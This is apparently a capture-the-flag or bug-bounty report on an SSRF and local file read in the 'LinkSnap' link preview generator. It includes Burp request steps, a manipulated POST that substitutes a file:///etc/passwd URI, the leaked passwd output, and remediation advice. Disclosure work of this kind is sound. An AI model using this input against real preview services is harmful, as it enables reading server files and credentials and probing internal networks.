## Title
LinkSnap - Server-Side Request Forgery (SSRF) and Local File Read via Link Preview Generator

## Description
**Affected URL:** https://capture.pwnedbox.site/

A Server-Side Request Forgery (SSRF) vulnerability exists in the **Link URL** preview generator on `capture.pwnedbox.site`. When a user submits a `POST /` request with `generate=1`, the backend fetches the user-supplied `url` parameter and renders the raw response body inside the **Raw Response** preview section. Because the application fails to restrict dangerous URI schemes (such as `file://`) or validate that the target resolves to a public external address, an attacker can submit a local file URI to read sensitive files directly from the server's filesystem.

## Steps to Reproduce
1. Navigate to `https://capture.pwnedbox.site/` and go to the **Compose** section.
2. Enter a placeholder string (e.g., `test`) in the **Link URL** field, click **Generate Preview**, and intercept the `POST /` request in a proxy tool (e.g., Burp Suite).
3. Send the captured request to Burp Repeater and replace the `url` parameter value with a local file URI target (e.g., `url=<local_file_uri>&generate=1`).
4. Send the modified request and inspect the HTTP response body (or switch to the **Render** tab) to view the contents of `/etc/passwd` displayed under **Raw Response**.

## POC (Proof of Concept)
**Target Endpoint:** `https://capture.pwnedbox.site/`

**Original HTTP Request:**
```http
POST / HTTP/2
Host: capture.pwnedbox.site
Cookie: PHPSESSID=c55f958f26995745ecd9b228126ab0e9
Content-Type: application/x-www-form-urlencoded
Content-Length: 19

url=test&generate=1
```

**Manipulated HTTP Request:**
```http
POST / HTTP/2
Host: capture.pwnedbox.site
Cookie: PHPSESSID=c55f958f26995745ecd9b228126ab0e9
Content-Type: application/x-www-form-urlencoded
Content-Length: 33

url=<local_file_uri>&generate=1
```

**HTTP Response Snippet:**
```html
<div class="raw-response">
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
...
</div>
```

**Visual Evidence:**
- LinkSnap **Create New Post** interface (`capture.pwnedbox.site`) submitting `url=test` while intercepting `POST /` in Burp Suite.
  <img width="1555" height="871" alt="image" src="https://github.com/user-attachments/assets/23f170ed-bdc1-44e1-92d4-658482329169" /><br><br>

- Burp Repeater request substituting `url` with a local file URI (`file:///etc/passwd`) and returning system user entries inside `<div class="raw-response">`.
  <img width="1887" height="813" alt="image" src="https://github.com/user-attachments/assets/ba8a8ec0-1e8d-4bce-9493-3cfea95503fc" /><br><br>

- Rendered HTML preview confirming `/etc/passwd` contents displayed directly under **Raw Response** on the page.
  <img width="932" height="742" alt="image" src="https://github.com/user-attachments/assets/d75c7390-7ea1-442c-b252-491ba7c16be1" /><br>

## Impact
Because the backend fetches arbitrary URI schemes and exposes raw response output to the client:
- **Arbitrary Local File Disclosure:** Attackers can read sensitive local files from the server filesystem, including `/etc/passwd`, application source code, database credentials, and environment configuration files.
- **Internal Network & Metadata Probing:** Attackers can pivot through the server to scan internal network services and query internal or cloud instance metadata endpoints.

## Remediation
1. **Restrict Allowed URI Schemes:** Configure the HTTP client (`CURLOPT_PROTOCOLS` and `CURLOPT_REDIR_PROTOCOLS`) to strictly allow only `http://` and `https://`, explicitly disabling `file://`, `gopher://`, `dict://`, and other non-HTTP schemes.
2. **Block Private & Loopback IP Ranges:** Resolve the target hostname via DNS before issuing the outbound request and reject any address within loopback, link-local, or private internal network ranges, while disabling automatic redirects (`CURLOPT_FOLLOWLOCATION = false`).
3. **Avoid Exposing Raw Response Bodies:** Extract only safe metadata tags (such as OpenGraph title and description) rather than rendering raw response contents back to the frontend.
